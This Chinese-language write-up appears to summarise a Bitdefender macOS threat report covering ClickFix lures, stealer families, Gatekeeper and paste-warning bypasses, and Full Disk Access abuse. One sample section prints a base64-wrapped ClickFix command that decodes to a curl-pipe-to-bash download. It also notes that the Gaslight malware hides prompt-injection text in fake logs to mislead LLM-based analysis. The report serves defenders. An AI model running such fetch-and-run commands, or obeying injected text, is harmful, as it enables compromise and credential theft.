# [事件] Bitdefender一年期macOS端点遥测报告揭示浏览器首道入口主导地位、加密勒索仅占万分之三与全盘访问风险全景案

* **攻击类型**：macOS 浏览器前门社会工程与高危权限诱导（ClickFix 恶意复制粘贴 `T1204.004`、伪验证码/系统故障修复/AI 工具安装器诱导 Terminal 执行 Base64 封装 AppleScript、隐蔽提权与 `Full Disk Access` / TCC 隐私权限手动放行、信息窃密木马与公证后门）
* **活跃时间与地区**：2025 年 8 月至 2026 年 7 月（完整一年期遥测窗口，部分月度趋势图含 2025 年 7 月；报告发布于 2026 年 9 月，PDF 归档于 2026 年 11 月） · 全球 macOS 受保护终端（按国家归因检测占比 Top 10：美国 27.3%、德国 9.0%、罗马尼亚 7.5%、英国/法国/加拿大各接近 6%，前十国家合计占 71.9%，其余 28.1% 分布于长尾市场，澳大利亚为亚太排名最高国家，荷兰、西班牙、意大利亦位列前十） · 报告披露全部定量指标：全年共采样超 15 亿条安全事件（1.5+ billion security events）；全量去重检测报告中，Web 与文档类（Web & Document）占 45.1%，木马（Trojan）占 24.8%，广告软件（Adware）占 18.9%，潜在不受欢迎应用（PUA）占 11.2%；剔除 Web 与文档类后，木马占 45.2%（较 2023 年的 51.8% 下降 6.7 个百分点）、广告软件占 34.4%（较 2023 年的 22.6% 上升 11.8 个百分点）、PUA 占 20.4%（较 2023 年的 25.3% 下降 4.5 个百分点）；Top 10 总体威胁中，弹窗广告（Popunder）、钓鱼、Cryxos 与 Acsogenixx/scogenixx 木马合计占 42.7%，通用与启发式恶意软件占 36.9%；信息窃密类（Stealer）占全窗口报告的 1.8%（剔除 2026 年 6 月 `Generic.JS.Stealer.X` 单月爆发后，月度占比由 2025 年中期的不足 1% 升至 2026 年中期的约 1.5%，提升约 0.54 个百分点）；macOS 原生文件加密勒索（FileCoder）签名仅占窗口期全部报告的 **0.028%**（20 个原生 FileCoder 签名，以 KeRanger 早期谱系重检为主）；报告窗口期苹果及第三方共追踪 805 个 CVE（701 个带评分 CVE 中 303 个 CVSS ≥ 7.0，含 84 个 Critical、219 个 High；主要修补组件含 WebKit 80 个、Kernel 56 个、AppleMobileFileIntegrity 23 个、Model I/O 19 个、CoreServices 18 个、ImageIO 16 个；13 个列入 CISA KEV，4 个带苹果官方“可能已被利用”标识的 0-day：`CVE-2025-43300`、`CVE-2025-43529`、`CVE-2025-14174`、`CVE-2026-20700`）；引用外部统计显示 ClickFix 在 2025 年占观察到的初始访问向量的 47%。
* **涉事软件与样本**：
  * **重点窃密与后门家族**：`Atomic Stealer (AMOS)`、`Odyssey`（重塑品牌后的 `Poseidon`）、`MacSync`、`Phexia`、`DigitStealer`、`Banshee`、`NovaStealer`、`PSW` 变体、`notnullOSX`、`NimDoor`（归因朝鲜 BlueNoroff / TA444，含签名 C++ 加载器 `InjectWithDyldArm64`、负载 `trojan1_arm64`、持久化 `CoreKitAgent`、外泄脚本 `upl` / `tlgrm` 与持久化脚本 `~/.ses`）、`Gaslight`（归因朝鲜 TraderTraitor / UNC4899，含 Rust 后门 `FLATROOF`、Nostr 解析器 `ROOFDECK`、独立 `CPython 3.10.18` 采集运行时及 38 条内嵌 LLM 提示注入伪日志）、`FlutterBridge` 与 `CrashStealer`（含 3 个经有效 Apple Developer ID 签名并通过苹果公证 Notarization 的变体：`PodcastsLounge` Developer ID `UBZDAAV97Y`、`PDF-Brain` Developer ID `FW9NHQ8922`、`PDF-Ninja` Developer ID `B73CHZ24Y8`，以及托管于 GitHub 并通过开发者工具站 `Werkbit` 分发的公证释放器）。
  * **浏览器前门及高频检测家族**：木马 Top 10 含 `GenericKD` / `Generic Trojans`（60.5%）、`Agent`（12.5%，常伪装为视频播放器或客服工具）、`Cryxos`（11.3%）、过境 Windows 样本 `Ramnit`/`Oroles`/`Ciusky`（9.9%）、`Downloader`（4.5%）、`Ransomware / FileCoder`、`Hidden HTML`；广告软件 Top 10 含 `Popunder`（47.6%）、`Cryxos`（24.9%）、`scogenixx`、`Bundlore`、`Genieo`、`Pirrit`、`Adload`；PUA Top 10 含 `Other`（41.0%）、`Grader`（16.8%）、`Wave`（10.6%）、`Paza`、`InstallMiez`、`HackTool`、`Miner`、`Agent`、`Impacket`、`AMCleaner`；窃密签名含 `Generic.ZoomStealer.C`、`Generic.ZoomStealer.D`、`Generic.ZoomStealer.D.82193338`、`Generic.PySpy.B`、`Trojan.Spy.PHP.CookStealer.B`、`Generic.DangerousPassword.Lazarus.D`、`Generic.PY.STEALER.B`、`Generic.PwShell.PrivilegeEscalation`、`Generic.Lua.Stealer.A`、`Generic.JS.Stealer.C`、`Generic.JS.Stealer.X`。
  * **涉诈伪装载体与 C2/机制**：伪装 `ChatGPT Atlas`、`Claude Code`、`Sora 2`、`Codex`、`Zoom SDK` 更新、Telegram Bot API 与 Nostr 协议 C2、WebSocket-over-TLS（Base64 + RC4 封装 JSON）、`com.apple.security.files.downloads.read-write` entitlement、macOS `TCC` 与 `Full Disk Access`（全盘访问权限）、`LaunchAgent` / `LaunchDaemon`、`applescript://` URL Scheme。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：浏览器前门触达与多主题社会工程诱饵

* **行为序列与强迫交互**：
  1. **Web 与广告生态成为绝对入口**：2025 年 8 月至 2026 年 7 月的去重遥测显示，Web 与文档威胁占全部 macOS 检测报告的 45.1%；剔除该类后，广告软件占比同比跃升 11.8 个百分点至 34.4%，其中 `Popunder`（47.6%）与 `Cryxos`（24.9%）合计占据 Adware Top 10 的 72.5%。攻击者不再优先尝试直接击穿 macOS 系统漏洞，而是通过钓鱼页、恶意广告（Malvertising）、强制跳转、伪造安全告警与欺骗性安装器把用户引入攻击链。
  2. **七大 ClickFix 诱饵主题精准分流**：报告汇总了 2024 年以来针对 macOS 的七类主流社工诱饵模板：
     - **假冒人机验证（Fake CAPTCHA）**：展示“我不是机器人”复选框，点击后引导向 Terminal 粘贴“验证令牌（token）”。
     - **音视频故障修复（Audio / video fix）**：伪造 Zoom / Google Meet / Microsoft Teams 通话报错，声称麦克风或摄像头故障，要求运行修复命令（如 DPRK UNC1069 结合深度伪造高管视频会议诱导执行 zsh 下载器）。
     - **AI 工具安装器（AI tool installer）**：自 2025 年 11 月起冒充 `ChatGPT Atlas`、`Claude Code`、`Sora 2`、`Codex` 等热门 AI 工具引导在 Terminal 执行命令或下载 DMG，投递 `MacSync`（AppleScript + Go 后门）。
     - **磁盘与浏览器修复（Disk / browser repair）**：借清理磁盘空间或浏览器版本过旧弹窗诱导 Terminal 粘贴，或经广告跳转触发 `applescript://` URL 绕过检测。
     - **软件/插件更新（Software update）**：自 2024 年中起以浏览器、插件或媒体编解码器更新为由诱导下载 DMG（投递 `AMOS` / `Poseidon`）。
     - **招聘/编程测试任务（Recruitment / coding task）**：通过邮件或私信发送伪造面试编程挑战，诱导在 VS Code / Terminal 加载项目或运行测试（如 DPRK Slow Pisces / Koi Stealer）。
     - **招聘/供应商文档发票（Recruiter document / invoice）**：邮件附件诱骗在 Office 启用宏进而调用 Terminal 下载窃密载荷。
  3. **跨平台社交引流与伪装 AI 摘要应用**：在定向攻击 `NimDoor` 中，攻击者冒充受害者熟人通过 Telegram 接洽并约入 Calendly 会议，以高管深度伪造形象和麦克风故障为由要求安装伪造 `Zoom SDK` 更新；在 `FlutterBridge` 恶意广告行动中，攻击者分发表面正常的 `PodcastsLounge`、`PDF-Brain`、`PDF-Ninja` 应用；`Cryxos` 则通过恶意 JavaScript 弹出假感染警告或声称浏览器已被锁定，逼迫用户致电诈骗客服、安装流氓软件或交出访问权。
* **真实诱骗原话 / 界面文案**：

> **【假人机验证与磁盘/软件修复页原话】**
> * `"I'm not a robot"`（“我不是机器人”）
> * `"run this to fix."`（“运行此命令以修复。”）
> * `"Reclaim disk space,"` `"clean up your Mac,"` `"your browser is out of date."`（“释放磁盘空间”、“清理你的 Mac”、“你的浏览器已过时。”）
> * `"load this project"` `"run this test."`（“加载此项目”、“运行此测试。”）
>
> **【原文转述话术】**
> * `Cryxos` 利用恶意 JavaScript 在浏览器内显示虚假感染警报，声称受害者的 Mac 已被感染或浏览器已被锁定（messages claiming that the Mac has been infected or the browser has been blocked），以此推动用户联系虚假技术支持、安装恶意软件或授予访问权限。
> * 假验证码页面在用户点击复选框后，宣称已向其分配一个待粘贴执行的“令牌（token）”。

#### 阶段 2：诱导复制粘贴执行与 Gatekeeper / 粘贴拦截绕过

* **行为序列与强迫交互**：
  1. **三步式“用户自执行”指令（ClickFix，MITRE ATT&CK `T1204.004`）**：针对普通 Mac 用户而非开发者，伪装页面给出极简三步操作指引，在用户点击复选框或“复制修复”按钮时悄然将 Base64 编码的 Shell 命令写入系统剪贴板：
     - 第一步：按下 `Cmd+Space` 打开 Spotlight 聚焦搜索；
     - 第二步：输入 `Terminal` 并打开终端应用；
     - 第三步：按下 `Cmd+V` 粘贴所谓的“令牌（token）”并按回车键（Return）。
  2. **以用户自身权限绕过 Gatekeeper**：当用户从 Finder 启动下载应用时，macOS 会触发 Gatekeeper 签名与公证检查；而当用户在 Terminal 中亲手粘贴并回车运行命令时，载荷在用户自身登录凭据与权限下直接通过管道从远端拉取并在内存中解码执行（`T1059.002` AppleScript 或 Shell），彻底跳过常规应用下载信任校验——用户本人成为了攻击者的“安装器”。
  3. **macOS Tahoe 26.4 粘贴告警与 `applescript://` 绕过对抗**：macOS Tahoe 26.4 在 `xprotectd` 中引入了原生的 Terminal 粘贴期告警（用户按下 `Cmd+V` 瞬间触发阻断提示，且该原生粘贴事件受私有 entitlement 限制，第三方安全工具无法直接订阅）。为绕过该检测，2026 年 4 月出现（由 Jamf 记录的）新型规避路径：利用 `applescript://` URL Scheme 直接唤起脚本编辑器（Script Editor）并通过 `osascript` 路由执行相同载荷，全程不触碰 Terminal，导致基于 Terminal 粘贴检测的平台提示完全静默。
  4. **已签名且通过苹果公证的合法外壳投毒**：`FlutterBridge` 三个变体（`PodcastsLounge` / `PDF-Brain` / `PDF-Ninja`）及 `CrashStealer` 释放器（经 `Werkbit` 与 GitHub 分发）均持有有效的 Apple Developer ID 签名并成功通过苹果公证（Notarization），可在苹果吊销证书和发布回溯 XProtect 规则之前直接绕过默认 Gatekeeper 拦截；`FlutterBridge` 还将恶意逻辑拆分至本地已签名二进制与 WebView 远程加载的 JavaScript 中，无需重新打包签名即可热更新攻击行为。
* **真实诱骗原话 / 界面文案**：

> **【ClickFix 终端粘贴分步诱导原话】**
> * `(1) Open Spotlight with Cmd+Space. (2) Type Terminal and open it. (3) Paste the 'token' with Cmd+V and press Return.`（“（1）使用 Cmd+Space 打开聚焦搜索。（2）输入 Terminal 并打开它。（3）使用 Cmd+V 粘贴‘令牌’并按回车键。”）

#### 阶段 3：端内假密码框、功能型外泄诱饵与 Full Disk Access 手动授权

* **行为序列与强迫交互**：
  1. **绕开 TCC 弹窗限制诱导手动开启 `Full Disk Access`**：苹果对 `Full Disk Access`（全盘内部存储访问权）未提供应用内一键弹窗授权路径，必须由用户亲自进入 `System Settings > Privacy & Security` 手动勾选开关。恶意软件在终端或本地界面通过引导步骤诱骗用户手动授予该项最高文件读取权限及其他 TCC 隐私权限，从而突破系统隔离读取受保护目录。
  2. **伪造 `'Application Helper'` 系统密码框与 `dscl` 静默验真**：由于读取 macOS 登录钥匙串（Keychain）通常需要用户登录密码，信息窃密家族（如 `AMOS`、`Odyssey`/`Poseidon`、`MacSync`、`Phexia`、`DigitStealer`、`Banshee`、`NovaStealer`、`CrashStealer`）会向桌面弹出高仿系统的 `'Application Helper'` 密码提示框，诱导用户输入管理员/登录口令，并在后台调用 `dscl -authonly` 校验输入密码的真实性。
  3. **借“AI 文档摘要”合法流程实施文档全量劫持**：`PDF-Brain` 与 `PDF-Ninja` 在界面中提供看似正常的 AI 文档摘要功能（打开文档 → 请求 AI 摘要 → 接收摘要结果）。用户在界面主动触发“请求摘要”时，应用将完整文档先行发送至攻击者控制的域名服务器完成窃密截留，再由后端转发给真实 AI 服务并将摘要回传给用户，使合法产品功能本身成为无感数据外泄通道。
* **真实诱骗原话 / 界面文案**：

> **【仿冒系统提权与助手弹窗文案】**
> * `'Application Helper'`（假冒系统“应用助手”密码请求框标题/身份标识）
>
> **【原文转述话术】**
> * 窃密木马通过弹出仿冒的 `'Application Helper'` 密码对话框礼貌性索取用户登录密码，或指示用户前往系统设置手动开启 `Full Disk Access`（全盘访问权限）。

#### 阶段 4：全量凭据、钥匙串、加密资产窃取与持久化驻留

* **行为序列与强迫交互**：
  1. **极低比例的勒索加密与绝对主导的静默窃密**：与 Windows 生态不同，macOS 原生文件加密勒索（FileCoder）在全年遥测中仅占 **0.028%**（绝大多数勒索标签实为跨平台中转的 Windows 样本）。攻击者将重心完全压在隐蔽度更高、变现更快的凭据与资产收割上：
     - **浏览器凭据与会话 Cookie（`T1555.003`、`T1539`）**：位居窃密能力频次榜首，批量读取 Arc、Brave、Firefox、Chrome、Edge 等浏览器的密码库、自动填充数据与活跃会话 Cookie 以直接接管在线账户。
     - **加密货币钱包与密码管理器**：`CrashStealer` 针对超 80 款加密货币钱包浏览器扩展及 14 款主流密码管理器实施定向窃取。
     - **macOS 钥匙串与系统/个人敏感文件（`T1555.001`、`T1005`、`T1552.001`）**：解锁并导出 `login` 与 `System` Keychain 凭据、系统元数据与硬件指纹、Apple Notes、通讯备份（如 `NimDoor` 使用 `tlgrm` 脚本窃取 Telegram 加密本地数据库）、Shell 历史、SSH 密钥、开发者与云凭据，以及桌面与文档目录文件。
  2. **多通道持久化与抗分析驻留**：
     - 常规家族通过写入 `LaunchAgent` / `LaunchDaemon` plist 实现登录自启；
     - `NimDoor` 双轨持久化：分支一由 `InjectWithDyldArm64` 解密并挂起启动合法 `Target Mach-O` 后注入 `trojan1_arm64` 建立 WebSocket-over-TLS（Base64 + RC4 加密 JSON）C2；分支二由 `CoreKitAgent` 将混淆 AppleScript 解码写入 `~/.ses`，每约 30 秒心跳上报进程并借助 AppleScript `run script` 持续执行远控指令；
     - `Gaslight`（在 2026 年 6 月下旬经 Cursor IDE 攻击 DevOps 工程师）由 Rust 后门 `FLATROOF` 通过 Telegram Bot API 伪装正常流量回连，并由 `ROOFDECK` 使用 Nostr 协议作为死信箱（dead-drop resolver）下发指令，同时下载独立 `CPython 3.10.18` 运行时执行 Python 采集模块。

---

### 真实样本静态逆向与代码对抗特征

* **ClickFix 剪贴板标准投递载荷形态（报告脱敏示例）**：
  ```bash
  bash <<< $(echo "Y3VybCAtcyAnaHR0cHM6Ly8[REDACTED-FOR-SAFETY]ZpcC91cGRhdGUuc2gnIHwgYmFzaA==" | base64 -d)
  ```
  - 利用 `echo ... | base64 -d` 隐藏真实下载 URL 与脚本意图，并通过 `$(...)` 命令替换结合 `bash <<< ...`（here-string）直接在内存中执行解码后的下载管道（`curl -s` 静默隐藏进度与绝大多数报错），避免二阶段载荷以明文文件形式落地磁盘。
* **绕过 Terminal 粘贴检测的 `applescript://` 路由**：
  - 针对 macOS Tahoe 26.4 在 `xprotectd` 中针对 Terminal 粘贴触发的平台阻断（受私有 entitlement 限制，第三方端点工具无法订阅），攻击者改用 `applescript://` URL Scheme 唤起 Script Editor 并交由 `osascript` 执行载荷，避开受监控的 Terminal 粘贴界面。
* **系统口令校验与进程注入原语**：
  - 本地假弹窗捕获口令后调用 `dscl -authonly` 校验登录密码有效性以解锁 Keychain；
  - `NimDoor` 的 C++ 加载器（签名 `InjectWithDyldArm64`）以挂起状态启动合法 `Target Mach-O` 后注入 `trojan1_arm64`，并通过 `CoreKitAgent` 写入 `~/.ses` 形成约 30 秒周期的 AppleScript 持久指令循环；
  - `FlutterBridge`（`PodcastsLounge` / `PDF-Brain` / `PDF-Ninja`）携带合法 Apple Developer ID 与公证票据，部分样本声明 `com.apple.security.files.downloads.read-write` entitlement，并将核心逻辑剥离至 WebView 动态拉取的远端 JavaScript。
* **针对大模型分析管线的提示注入对抗（`Gaslight`）**：
  - `Gaslight` 载荷内部硬编码了 38 条伪造的常规 macOS 系统日志输出，实际内嵌 Prompt Injection（提示注入）文本，专门用于干扰和误导基于 LLM 的自动化恶意软件分析与研判流水线。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [One Year of Endpoint Insights Reveals That the Browser Is the Front Door: Bitdefender macOS Threat Report 2026](https://blogapp.bitdefender.com/hotforsecurity/content/files/2026/11/Bitdefender-macOS-Threat-Report-2026.pdf)
